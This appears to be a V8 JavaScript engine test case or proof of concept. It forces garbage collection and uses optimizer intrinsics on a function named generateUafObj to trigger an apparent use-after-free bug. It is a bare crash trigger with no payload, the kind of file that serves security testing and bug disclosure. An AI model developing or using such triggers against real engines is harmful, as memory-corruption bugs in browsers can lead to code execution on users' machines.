let o1 = {f: 0};
gc();
gc({type: "minor"});
let mark_obj = {};
for (let i = 0; i < 70; i++) {
    o1[i] = {};
}
    new Array(0x4000);
function generateUafObj(mark_obj) {
    /*
    */
    let uaf = {};
    uaf.f = uaf;
    Object.assign(mark_obj, uaf);
}
__native_PrepareFunctionForOptimization(generateUafObj);
generateUafObj({});
__native_OptimizeFunctionOnNextCall(generateUafObj);
generateUafObj(mark_obj);
